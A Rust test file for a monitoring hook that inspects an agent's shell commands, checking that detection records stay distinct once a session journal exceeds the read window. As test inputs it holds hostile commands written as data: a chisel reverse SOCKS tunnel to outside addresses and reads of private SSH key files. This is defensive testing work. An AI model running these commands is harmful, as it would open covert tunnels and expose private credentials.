//! Every journal line has an identity of its own, whatever part of the journal a
//! hook reads it with. The commands are data: nothing hands one to a shell.

use crate::common;

use std::collections::BTreeSet;
use std::io::Write;

use common::Harness;
use serde_json::{Value, json};
use telltale_schema::hooks_record::HooksRecordV1;

/// Fills the session's journal beyond what one hook reads of it.
fn fill(h: &Harness, lines: usize) {
    let sessions = h.dir.path().join("state/sessions");
    let session = std::fs::read_dir(sessions).unwrap().next().unwrap();
    let journal = session.unwrap().path().join("journal.jsonl");
    let mut journal = std::fs::OpenOptions::new()
        .append(true)
        .open(journal)
        .unwrap();
    for n in 0..lines {
        let line = json!({
            "type": "user", "sessionId": h.session_id, "uuid": format!("tth-prompt-filler-{n}"),
            "timestamp": "2026-09-17T10:00:00.000Z",
            "message": {"role": "user", "content": "go on"},
        });
        writeln!(journal, "{line}").unwrap();
    }
}

/// The delivery keys, coordinates and finding IDs of each action of a decision.
fn identities(record: &Value) -> Vec<(String, BTreeSet<String>)> {
    HooksRecordV1::from_json(&serde_json::to_vec(record).unwrap()).unwrap();
    let actions = record["telltale"].as_array().unwrap();
    let of = |action: &Value| {
        let record = &action["record"];
        let bytes = serde_json::to_vec(record).unwrap();
        let parsed = telltale_core::ActionRecordV1::from_json(&bytes).unwrap();
        let findings = record["canonical_findings"].as_array().unwrap();
        let findings = findings.iter().map(|f| f["finding_id"].as_str().unwrap());
        let mut all = BTreeSet::from([parsed.coordinate.clone()]);
        all.extend(parsed.delivery_aliases());
        all.extend(findings.map(str::to_owned));
        (parsed.rule_ids.join(","), all)
    };
    actions.iter().map(of).collect()
}

#[test]
fn different_calls_share_no_identity_once_the_journal_is_longer_than_the_window() {
    let mut h = Harness::with(|config| config.mode = telltale_core::hooks::config::Mode::Observe);
    h.pre_bash("first", "ls");
    fill(&h, 300);
    let calls = [
        ("a", "chisel client 203.0.113.9:8080 R:socks"),
        ("b", "chisel client 203.0.113.10:9090 R:socks"),
        ("c", "cat ~/.ssh/id_rsa"),
        ("d", "cat ~/.ssh/id_ed25519"),
    ];
    let mut seen = BTreeSet::new();
    let mut rules = BTreeSet::new();
    for (id, command) in calls {
        h.pre_bash(id, command);
        let decision = h.records("decision").pop().unwrap();
        assert_eq!(decision["evaluation"]["window_truncated"], true, "{id}");
        let actions = identities(&decision);
        assert!(!actions.is_empty(), "{id}");
        let mut own = BTreeSet::new();
        for (rule, identities) in actions {
            rules.insert(rule);
            own.extend(identities);
        }
        let shared = seen.intersection(&own).collect::<Vec<_>>();
        assert!(shared.is_empty(), "{id} {shared:?}");
        seen.extend(own);
    }
    let process = |rule: &String| rule.starts_with("procchain.");
    assert!(rules.iter().any(process), "{rules:?}");
    assert!(!rules.iter().all(process), "{rules:?}");
}
